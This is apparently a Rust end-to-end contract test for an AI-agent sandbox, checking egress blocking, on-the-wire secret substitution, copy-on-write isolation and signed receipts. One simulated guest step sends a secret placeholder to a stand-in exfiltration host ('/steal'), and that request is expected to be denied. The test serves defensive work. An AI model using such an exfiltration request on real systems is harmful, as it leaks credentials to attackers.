//! End-to-end offline contract test for ADR `chrysopoet/sandbox/local-agent-ui-gateway-integration`
//! (claim `c1`):
//!
//! Exercises a mock local agent UI / HTTP model gateway invoking `poet-sandbox-hook` in both MCP
//! stdio mode (`sandbox_status`, `sandbox_exec`, `sandbox_read_patch`) and PreToolUse hook mode
//! over a real `poet-sandbox` + `poet-proxy` (`RelayEgress`) + `DiskCloner` + `poet-sandbox-receipt`
//! stack with zero runtime coupling to any external UI.
//!
//! Verifies:
//! 1. Blocked-host denial (`403` + `egress_denied` + `allowed: false` in the sealed boundary log).
//! 2. Host-bound placeholder secret substitution on the wire (`poet-sandbox-placeholder-GATEWAY_TOKEN`
//!    -> real secret delivered only to the allowed host; never present in guest env, policy debug
//!    output, or signed receipt; refused on non-allowed hosts).
//! 3. Copy-on-write changeset capture (`DiskCloner` isolates guest writes, produces a reviewable
//!    patch confined to `data_dir/runs/<kept>/changes.patch`, leaves host repo untouched, and
//!    rejects path-traversal patch reads).
//! 4. Cryptographic receipt verification (`Ed25519` + `ML-DSA-65` via `poet-sandbox-receipt`) plus
//!    negative-control rejection of a tampered boundary log.

#![cfg(unix)]

use std::cell::RefCell;
use std::collections::{BTreeMap, BTreeSet};
use std::fs;
use std::io::{Cursor, Read, Write};
use std::net::{SocketAddr, TcpListener};
use std::os::unix::net::UnixStream;
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::{Arc, Mutex};

use poet_sandbox::{
    placeholder_for, Change, CloneCommand, CloneRun, CloneSource, Error as SandboxError, Guest,
    GuestCommand, GuestExit, GuestOutcome, GuestReport, KeepOutcome, Machine, Request, RootImage,
    Sandbox, TerminalEvent, Usage, World, WORKSPACE_GUEST_PATH,
};
use poet_sandbox_clone::DiskCloner;
use poet_sandbox_data::Locations;
use poet_sandbox_hook::mcp::{serve, McpConfig, PROTOCOL_VERSION};
use poet_sandbox_hook::{
    decide, parse_hook_input, Config as HookConfig, Counts, Error as HookError, Exit, Finished,
    Host as HookHost, PolicyState, Seed, SeedRequest, SessionEvent, SessionRequest, Stream,
    Verdict,
};
use poet_sandbox_policy::{Context, Policy, PolicyFile};
use poet_sandbox_receipt::{receipt_json, verify, Error as ReceiptError, ReceiptKey};
use poet_sandbox_relay::RelayEgress;
use poet_sandbox_testkit::{FakeMachine, FakeSecretStore, FAKE_BUILD};
use poet_sandbox_vm::Secrets;
use serde_json::{json, Value};

const ALLOWED_GATEWAY_HOST: &str = "model-gateway.local.test";
const BLOCKED_EXFIL_HOST: &str = "exfil.blocked.test";
const SECRET_NAME: &str = "GATEWAY_TOKEN";
const REAL_SECRET_VALUE: &str = "sk-live-gateway-secret-948271";
const ROOT_DIGEST: &str = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef";

/// Local HTTP stand-in acting as the allowed upstream model gateway, recording raw incoming
/// requests so the test can assert placeholder substitution happened strictly inside `poet-proxy`.
fn start_allowed_gateway_standin() -> (SocketAddr, Arc<Mutex<Vec<String>>>) {
    let listener = TcpListener::bind("127.0.0.1:0").expect("bind local stand-in gateway");
    let addr = listener.local_addr().unwrap();
    let seen_requests = Arc::new(Mutex::new(Vec::<String>::new()));
    let seen_bg = Arc::clone(&seen_requests);
    std::thread::spawn(move || {
        for stream in listener.incoming() {
            let Ok(mut stream) = stream else { break };
            let mut head = Vec::new();
            let mut byte = [0u8; 1];
            while !head.ends_with(b"\r\n\r\n") && stream.read(&mut byte).unwrap_or(0) == 1 {
                head.push(byte[0]);
            }
            let text = String::from_utf8_lossy(&head).into_owned();
            seen_bg.lock().unwrap().push(text);
            let body = r#"{"ok":true,"model":"local-gateway"}"#;
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                body.len()
            );
            let _ = stream.write_all(resp.as_bytes());
        }
    });
    (addr, seen_requests)
}

/// Sends a plain HTTP GET request through the `poet-proxy` Unix socket relay carrying `auth_header`.
fn send_via_relay(relay_socket: &Path, host: &str, path: &str, auth_header: &str) -> (u16, String) {
    let mut stream = UnixStream::connect(relay_socket).expect("connect to poet-proxy relay");
    let req = format!(
        "GET {path} HTTP/1.1\r\nHost: {host}\r\nAuthorization: Bearer {auth_header}\r\nConnection: close\r\n\r\n"
    );
    stream.write_all(req.as_bytes()).unwrap();
    let mut raw = String::new();
    stream.read_to_string(&mut raw).unwrap();
    let status = raw
        .split_whitespace()
        .nth(1)
        .and_then(|s| s.parse().ok())
        .expect("HTTP status code from relay");
    let body = raw.split("\r\n\r\n").nth(1).unwrap_or("").to_string();
    (status, body)
}

/// Offline stand-in [`Machine`] that executes inside the CoW copy (`world.workspace`) and sends
/// real HTTP traffic through `world.relay` (backed by real `poet-proxy`).
struct GatewayGuestMachine {
    placeholder: String,
    observed_exfil_status: Arc<Mutex<Option<(u16, String)>>>,
    observed_allowed_status: Arc<Mutex<Option<(u16, String)>>>,
}

struct GatewayGuest {
    inner: Box<dyn Guest>,
    workspace: PathBuf,
    relay: PathBuf,
    placeholder: String,
    observed_exfil_status: Arc<Mutex<Option<(u16, String)>>>,
    observed_allowed_status: Arc<Mutex<Option<(u16, String)>>>,
}

impl Machine for GatewayGuestMachine {
    fn boot(&self, world: &World) -> Result<Box<dyn Guest>, SandboxError> {
        let inner = FakeMachine::default().boot(world)?;
        let workspace = world
            .grants
            .iter()
            .find(|g| g.guest == WORKSPACE_GUEST_PATH)
            .expect("world must mount /work CoW workspace")
            .host
            .clone();
        let relay = world
            .relay
            .clone()
            .expect("every gateway sandbox world must receive the poet-proxy relay socket");
        Ok(Box::new(GatewayGuest {
            inner,
            workspace,
            relay,
            placeholder: self.placeholder.clone(),
            observed_exfil_status: Arc::clone(&self.observed_exfil_status),
            observed_allowed_status: Arc::clone(&self.observed_allowed_status),
        }))
    }
}

impl Guest for GatewayGuest {
    fn check(&mut self) -> Result<GuestReport, SandboxError> {
        self.inner.check()
    }

    fn exec(&mut self, command: &GuestCommand) -> Result<GuestOutcome, SandboxError> {
        // Verify guest never sees the real secret in its environment or argv.
        assert!(
            !command
                .argv
                .iter()
                .any(|a| a.to_string_lossy().contains(REAL_SECRET_VALUE)),
            "real secret leaked into guest command argv"
        );
        assert!(
            !command
                .env
                .iter()
                .any(|(_, v)| v.to_string_lossy().contains(REAL_SECRET_VALUE)),
            "real secret leaked into guest environment"
        );
        assert!(
            !self.placeholder.contains(REAL_SECRET_VALUE),
            "placeholder must not contain real secret"
        );

        // 1. Guest attempts to exfiltrate the placeholder to a blocked host -> denied by poet-proxy.
        let blocked = send_via_relay(&self.relay, BLOCKED_EXFIL_HOST, "/steal", &self.placeholder);
        *self.observed_exfil_status.lock().unwrap() = Some(blocked);

        // 2. Guest calls the allowed model gateway with the placeholder -> substituted by poet-proxy.
        let allowed = send_via_relay(
            &self.relay,
            ALLOWED_GATEWAY_HOST,
            "/v1/models",
            &self.placeholder,
        );
        *self.observed_allowed_status.lock().unwrap() = Some(allowed);

        // 3. Guest writes a new file inside the isolated CoW workspace copy (never touching host repo).
        let out_dir = self.workspace.join("generated");
        fs::create_dir_all(&out_dir).unwrap();
        fs::write(out_dir.join("bridge_ok.txt"), "sandboxed-gateway-output\n").unwrap();

        Ok(GuestOutcome {
            exit: GuestExit::Code(0),
            stdout: b"gateway tool executed inside sandbox\n".to_vec(),
            stderr: Vec::new(),
            truncated: false,
        })
    }

    fn terminal(
        &mut self,
        command: &GuestCommand,
        rows: u16,
        cols: u16,
        events: std::sync::mpsc::Receiver<TerminalEvent>,
    ) -> Result<GuestOutcome, SandboxError> {
        self.inner.terminal(command, rows, cols, events)
    }

    fn keep(&mut self, command: &GuestCommand) -> Result<KeepOutcome, SandboxError> {
        self.inner.keep(command)
    }

    fn start_clone(
        &mut self,
        source: &CloneSource,
        command: &CloneCommand,
    ) -> Result<Box<dyn CloneRun>, SandboxError> {
        self.inner.start_clone(source, command)
    }

    fn stop(self: Box<Self>) -> Result<Usage, SandboxError> {
        self.inner.stop()
    }
}

/// Bridges `poet-sandbox-hook`'s [`HookHost`] port directly to a real [`Sandbox`] + [`DiskCloner`]
/// + [`RelayEgress`] + [`ReceiptKey`] so MCP JSON-RPC calls exercise the full sandbox contract.
struct RealSandboxHookHost {
    repo: PathBuf,
    root_img: PathBuf,
    copies_dir: PathBuf,
    relay_dir: PathBuf,
    policy_path: PathBuf,
    policy: Policy,
    receipt_key: Arc<ReceiptKey>,
    standin_addr: SocketAddr,
    placeholder: String,
    observed_exfil_status: Arc<Mutex<Option<(u16, String)>>>,
    observed_allowed_status: Arc<Mutex<Option<(u16, String)>>>,
    kept_patches: RefCell<BTreeMap<String, Vec<u8>>>,
}

impl HookHost for RealSandboxHookHost {
    fn git_root(&self, dir: &Path) -> Option<PathBuf> {
        if dir.starts_with(&self.repo) {
            Some(self.repo.clone())
        } else {
            None
        }
    }

    fn policy(&self, _root: &Path) -> Result<PolicyState, HookError> {
        Ok(PolicyState::Present(self.policy_path.clone()))
    }

    fn session(
        &self,
        request: &SessionRequest,
        event: &mut dyn FnMut(SessionEvent),
    ) -> Result<(), HookError> {
        let cloner = DiskCloner::new(&self.copies_dir);
        let addr = self.standin_addr;
        let egress = RelayEgress::with_local_resolver(&self.relay_dir, move |host: &str| {
            if host.starts_with(ALLOWED_GATEWAY_HOST) {
                Ok(addr)
            } else {
                Err(std::io::Error::other("unexpected host resolution"))
            }
        });
        let machine = GatewayGuestMachine {
            placeholder: self.placeholder.clone(),
            observed_exfil_status: Arc::clone(&self.observed_exfil_status),
            observed_allowed_status: Arc::clone(&self.observed_allowed_status),
        };
        let sandbox = Sandbox::new(&cloner, &machine, &egress, FAKE_BUILD);
        let sandbox_req = Request {
            source: request.root.clone(),
            grants: vec![],
            rules: self.policy.rules.clone(),
            memory_mib: self.policy.memory_mib,
            cpus: self.policy.cpus,
            review: vec![],
            skip: vec![],
            skip_ignored: false,
            toolchains: vec![],
            ports: vec![],
            proxy_port: poet_sandbox::DEFAULT_PROXY_PORT,
            sockets: vec![],
            root_image: RootImage {
                image: self.root_img.clone(),
                image_digest: ROOT_DIGEST.into(),
            },
            terminal: false,
            layer: false,
            seeds: vec![],
        };

        let mut session = sandbox
            .open(sandbox_req)
            .map_err(|e| HookError::SandboxFailed {
                code: None,
                detail: e.to_string(),
            })?;
        let outcome = session
            .exec(GuestCommand::new(request.argv.clone()))
            .map_err(|e| HookError::SandboxFailed {
                code: None,
                detail: e.to_string(),
            })?;
        event(SessionEvent::Output(
            Stream::Stdout,
            String::from_utf8_lossy(&outcome.stdout).into_owned(),
        ));
        event(SessionEvent::Exited(Exit::Code(0)));

        let run = session.finish().map_err(|e| HookError::SandboxFailed {
            code: None,
            detail: e.to_string(),
        })?;

        // Build and cryptographically sign the receipt (Ed25519 + ML-DSA-65) with sealed boundary log.
        let receipt_body = receipt_json(&run.receipt, &self.receipt_key).map_err(|e| {
            HookError::SandboxFailed {
                code: None,
                detail: e.to_string(),
            }
        })?;
        let signature =
            self.receipt_key
                .sign(&receipt_body)
                .map_err(|e| HookError::SandboxFailed {
                    code: None,
                    detail: e.to_string(),
                })?;
        let signed_doc = json!({
            "receipt": receipt_body,
            "signature": signature,
        });

        let patch_buf = run
            .workspace
            .patch()
            .map_err(|e| HookError::SandboxFailed {
                code: None,
                detail: e.to_string(),
            })?;
        let paths: BTreeSet<String> = run
            .receipt
            .changeset
            .added
            .iter()
            .map(|change| poet_sandbox::relative_text(&change.path))
            .collect();
        assert_eq!(
            run.receipt.changeset.added,
            vec![
                Change::directory("generated"),
                Change::file("generated/bridge_ok.txt"),
            ]
        );
        let kept_id = "abcdef0123456789abcdef0123456789".to_string();
        self.kept_patches
            .borrow_mut()
            .insert(kept_id.clone(), patch_buf.into_bytes());
        run.workspace
            .delete()
            .map_err(|e| HookError::SandboxFailed {
                code: None,
                detail: e.to_string(),
            })?;

        event(SessionEvent::Finished(Finished {
            kept: Some(kept_id),
            changes: Counts {
                added: run.receipt.changeset.added.len() as u64,
                changed: run.receipt.changeset.changed.len() as u64,
                deleted: run.receipt.changeset.deleted.len() as u64,
            },
            paths,
            ignored: Counts::default(),
            policy_line: Some(format!(
                "hosts = [\"{ALLOWED_GATEWAY_HOST}\", \"{BLOCKED_EXFIL_HOST}\"]"
            )),
            receipt: serde_json::to_string(&signed_doc).unwrap(),
        }));
        Ok(())
    }

    fn patch(
        &self,
        kept: &str,
        out: &Path,
        _paths: &BTreeSet<String>,
    ) -> Result<BTreeSet<String>, HookError> {
        let bytes = self
            .kept_patches
            .borrow()
            .get(kept)
            .cloned()
            .unwrap_or_default();
        if let Some(parent) = out.parent() {
            fs::create_dir_all(parent).map_err(|e| HookError::Io {
                path: parent.display().to_string(),
                detail: e.to_string(),
            })?;
        }
        fs::write(out, bytes).map_err(|e| HookError::Io {
            path: out.display().to_string(),
            detail: e.to_string(),
        })?;
        Ok(BTreeSet::new())
    }

    fn delete_kept(&self, _kept: &str) -> Result<(), HookError> {
        Ok(())
    }

    fn condense(&self, _command: &str, _output: &str, _full: &Path) -> Option<String> {
        None
    }

    fn write(&self, path: &Path, bytes: &[u8]) -> Result<(), HookError> {
        if let Some(parent) = path.parent() {
            fs::create_dir_all(parent).map_err(|e| HookError::Io {
                path: parent.display().to_string(),
                detail: e.to_string(),
            })?;
        }
        fs::write(path, bytes).map_err(|e| HookError::Io {
            path: path.display().to_string(),
            detail: e.to_string(),
        })
    }

    fn read(&self, path: &Path) -> Result<Option<Vec<u8>>, HookError> {
        match fs::read(path) {
            Ok(bytes) => Ok(Some(bytes)),
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(None),
            Err(e) => Err(HookError::Io {
                path: path.display().to_string(),
                detail: e.to_string(),
            }),
        }
    }

    fn repository_files(&self, _root: &Path) -> Result<Vec<String>, HookError> {
        Ok(vec!["README.md".into()])
    }

    fn seeds(&self, _root: &Path) -> Result<Vec<Seed>, HookError> {
        Ok(vec![])
    }

    fn make_seed(&self, _request: &SeedRequest) -> Result<Seed, HookError> {
        unreachable!("no seed fill needed for this contract test")
    }

    fn delete_seed(&self, _root: &Path, _digest: &str) -> Result<(), HookError> {
        Ok(())
    }
}

fn init_git_repo(repo: &Path) {
    let run_git = |args: &[&str]| {
        let status = Command::new("git")
            .args(args)
            .current_dir(repo)
            .env("GIT_CONFIG_NOSYSTEM", "1")
            .env("GIT_CONFIG_GLOBAL", "/dev/null")
            .env("GIT_AUTHOR_NAME", "test")
            .env("GIT_AUTHOR_EMAIL", "test@example.invalid")
            .env("GIT_COMMITTER_NAME", "test")
            .env("GIT_COMMITTER_EMAIL", "test@example.invalid")
            .status()
            .expect("spawn git");
        assert!(status.success(), "git {args:?} failed with {status}");
    };
    run_git(&["init", "-q"]);
    run_git(&["add", "README.md"]);
    run_git(&["commit", "-q", "-m", "initial"]);
}

#[test]
fn mock_gateway_mcp_and_hook_enforce_egress_secrets_cow_and_signed_receipts() {
    let scratch = tempfile::tempdir().unwrap();
    let home = fs::canonicalize(scratch.path()).unwrap();
    let repo = home.join("project");
    let data_dir = home.join("hook-data");
    let copies_dir = home.join("copies");
    let relay_dir = home.join("relays");
    let root_img = home.join("root.img");
    let outside_sentinel = home.join("host-only-sentinel.txt");
    fs::create_dir_all(&repo).unwrap();
    fs::create_dir_all(&copies_dir).unwrap();
    fs::create_dir_all(&relay_dir).unwrap();
    fs::write(repo.join("README.md"), "# demo project\n").unwrap();
    init_git_repo(&repo);
    fs::write(&root_img, "offline root image").unwrap();
    fs::write(&outside_sentinel, "host-untouched").unwrap();

    // 1. Configure workspace secret store and egress policy (allow only ALLOWED_GATEWAY_HOST).
    let locations = Locations::at(home.clone(), home.clone());
    let (workspace, _) = locations.locate_or_create_workspace(&repo).unwrap();
    let secret_store = FakeSecretStore::default();
    let secrets = Secrets::new(locations, Arc::new(secret_store));
    secrets
        .write(&repo, SECRET_NAME, REAL_SECRET_VALUE.as_bytes())
        .unwrap();

    let policy_toml = format!(
        "memory_mib = 256\ncpus = 1\nhosts = [\"{ALLOWED_GATEWAY_HOST}\"]\n\
         [[secrets]]\nname = \"{SECRET_NAME}\"\nhosts = [\"{ALLOWED_GATEWAY_HOST}\"]\n"
    );
    let policy_path = home.join("policy.toml");
    fs::write(&policy_path, &policy_toml).unwrap();
    let policy_file = PolicyFile {
        network: poet_sandbox_policy::parse(&policy_toml).unwrap().network,
        ..poet_sandbox_policy::default_file(1)
    };
    let read_secret = |name: &str| {
        secrets
            .read(&workspace, name)
            .map_err(|err| err.to_string())
    };
    let policy = Policy::from_file(
        policy_file,
        &Context {
            home: &home,
            secret: &read_secret,
        },
    )
    .unwrap();
    // Policy debug formatting must never reveal the plaintext secret.
    assert!(!format!("{:?}", policy.rules).contains(REAL_SECRET_VALUE));

    let receipt_key = secrets.receipt_key().unwrap();
    let (standin_addr, seen_upstream) = start_allowed_gateway_standin();
    let observed_exfil = Arc::new(Mutex::new(None));
    let observed_allowed = Arc::new(Mutex::new(None));
    let placeholder = placeholder_for(SECRET_NAME);

    let host = RealSandboxHookHost {
        repo: repo.clone(),
        root_img,
        copies_dir,
        relay_dir,
        policy_path,
        policy,
        receipt_key: receipt_key.clone(),
        standin_addr,
        placeholder: placeholder.clone(),
        observed_exfil_status: Arc::clone(&observed_exfil),
        observed_allowed_status: Arc::clone(&observed_allowed),
        kept_patches: RefCell::new(BTreeMap::new()),
    };

    // 2. Verify PreToolUse hook mode cleanly claims a gateway shell command (zero UI coupling).
    let hook_payload = json!({
        "tool_name": "Bash",
        "tool_input": { "command": "cargo test --quiet" },
        "cwd": repo.to_string_lossy()
    })
    .to_string();
    let parsed_hook = parse_hook_input(&hook_payload)
        .expect("parse gateway hook payload")
        .expect("Bash hook payload must produce a HookCall");
    let hook_cfg = HookConfig::parse(
        ".poet-sandbox/hook.toml",
        "commands = [\"cargo test\"]\nexclude = [\"git status\"]\nrequire_policy = true\n",
    )
    .expect("parse hook config");
    assert_eq!(
        decide(&hook_cfg, &parsed_hook, &host),
        Verdict::Claim {
            kind: "cargo test".to_string(),
            root: repo.clone(),
        }
    );

    // 3. Drive the MCP stdio JSON-RPC lifecycle as a local agent UI / gateway client.
    let mcp_cfg = McpConfig {
        default_dir: repo.clone(),
        data_dir: data_dir.clone(),
        use_seeds: false,
        condense: false,
    };
    let patch_path = data_dir
        .join("runs")
        .join("abcdef0123456789abcdef0123456789")
        .join("changes.patch");
    let rpc_script = [
        json!({"jsonrpc":"2.0","id":1,"method":"initialize","params":{}}).to_string(),
        json!({"jsonrpc":"2.0","method":"notifications/initialized"}).to_string(),
        json!({"jsonrpc":"2.0","id":2,"method":"tools/list"}).to_string(),
        json!({"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"sandbox_status","arguments":{}}}).to_string(),
        json!({"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"sandbox_exec","arguments":{"command":"cargo test --quiet"}}}).to_string(),
        json!({"jsonrpc":"2.0","id":5,"method":"tools/call","params":{"name":"sandbox_read_patch","arguments":{"patch": patch_path.to_string_lossy()}}}).to_string(),
        json!({"jsonrpc":"2.0","id":6,"method":"tools/call","params":{"name":"sandbox_read_patch","arguments":{"patch": outside_sentinel.to_string_lossy()}}}).to_string(),
    ]
    .join("\n")
        + "\n";

    let mut rpc_out = Vec::new();
    serve(
        &host,
        &mcp_cfg,
        &mut Cursor::new(rpc_script.as_bytes()),
        &mut rpc_out,
    )
    .expect("MCP stdio serve");
    let responses: Vec<Value> = String::from_utf8(rpc_out)
        .unwrap()
        .lines()
        .map(|line| serde_json::from_str(line).unwrap())
        .collect();
    assert_eq!(responses.len(), 6);
    assert_eq!(responses[0]["result"]["protocolVersion"], PROTOCOL_VERSION);
    assert_eq!(responses[1]["result"]["tools"].as_array().unwrap().len(), 3);
    assert_eq!(
        responses[2]["result"]["structuredContent"]["policy"]["state"],
        "present"
    );

    // 4. Verify sandbox_exec structured output, CoW changeset isolation, and patch confinement.
    let exec_result = &responses[3]["result"];
    assert_eq!(
        exec_result["isError"], false,
        "sandbox_exec failed: {exec_result:#}"
    );
    assert_eq!(exec_result["structuredContent"]["changes"]["added"], 2);
    let patch_read = &responses[4]["result"];
    assert_eq!(
        patch_read["isError"], false,
        "sandbox_read_patch failed: {patch_read:#}"
    );
    let patch_text = patch_read["content"][0]["text"].as_str().unwrap();
    assert!(
        patch_text.contains("generated/bridge_ok.txt"),
        "{patch_text}"
    );
    assert!(
        patch_text.contains("+sandboxed-gateway-output"),
        "{patch_text}"
    );
    // Out-of-runs-directory read must be refused (no host escape via MCP patch reader).
    assert_eq!(responses[5]["result"]["isError"], true);
    // Host repository and outside sentinel must remain completely untouched.
    assert!(!repo.join("generated/bridge_ok.txt").exists());
    assert_eq!(
        fs::read_to_string(&outside_sentinel).unwrap(),
        "host-untouched"
    );

    // 5. Verify blocked-host denial and placeholder secret substitution through real poet-proxy.
    let (exfil_status, exfil_body) = observed_exfil
        .lock()
        .unwrap()
        .clone()
        .expect("guest attempted blocked host");
    assert_eq!(exfil_status, 403);
    assert!(exfil_body.contains("egress_denied"), "{exfil_body}");
    assert!(!exfil_body.contains(REAL_SECRET_VALUE));

    let (allowed_status, allowed_body) = observed_allowed
        .lock()
        .unwrap()
        .clone()
        .expect("guest called allowed gateway");
    assert_eq!(allowed_status, 200);
    assert!(allowed_body.contains("\"ok\":true"), "{allowed_body}");

    let upstream_reqs = seen_upstream.lock().unwrap();
    assert_eq!(upstream_reqs.len(), 1);
    assert!(
        upstream_reqs[0].contains(&format!("Authorization: Bearer {REAL_SECRET_VALUE}")),
        "poet-proxy must substitute real secret for allowed host; got: {}",
        upstream_reqs[0]
    );
    assert!(
        !upstream_reqs[0].contains(&placeholder),
        "placeholder must not remain on the upstream wire"
    );

    // 6. Verify signed receipt written by poet-sandbox-hook and negative control on tampering.
    let receipt_path = exec_result["structuredContent"]["receipt"]
        .as_str()
        .expect("receipt path in MCP structuredContent");
    let receipt_text = fs::read_to_string(receipt_path).expect("read signed receipt file");
    assert!(
        !receipt_text.contains(REAL_SECRET_VALUE),
        "signed receipt must never contain plaintext secret"
    );
    let mut receipt_doc: Value = serde_json::from_str(&receipt_text).unwrap();
    let verified = verify(&receipt_doc).expect("signed receipt and sealed boundary log verify");
    assert_eq!(verified.public_key, receipt_key.public_key());

    // Confirm boundary log recorded both the blocked host (denied) and allowed host (substituted).
    let events = receipt_doc["receipt"]["decisions"]["events"]
        .as_array()
        .expect("sealed boundary log events");
    assert_eq!(events.len(), 2);
    assert_eq!(events[0]["event"]["host"], BLOCKED_EXFIL_HOST);
    assert_eq!(events[0]["event"]["allowed"], false);
    assert_eq!(events[1]["event"]["host"], ALLOWED_GATEWAY_HOST);
    assert_eq!(events[1]["event"]["allowed"], true);
    assert_eq!(events[1]["event"]["substitutions"], json!(1));

    // Negative control: tampering with a boundary-log event breaks the cryptographic chain.
    receipt_doc["receipt"]["decisions"]["events"][0]["event"]["allowed"] = json!(true);
    let err = verify(&receipt_doc).expect_err("tampered boundary log must fail verification");
    assert!(
        matches!(
            err,
            ReceiptError::LogBroken { index: 0 } | ReceiptError::Invalid(_)
        ),
        "expected tampered boundary log rejection, got {err:?}"
    );
}
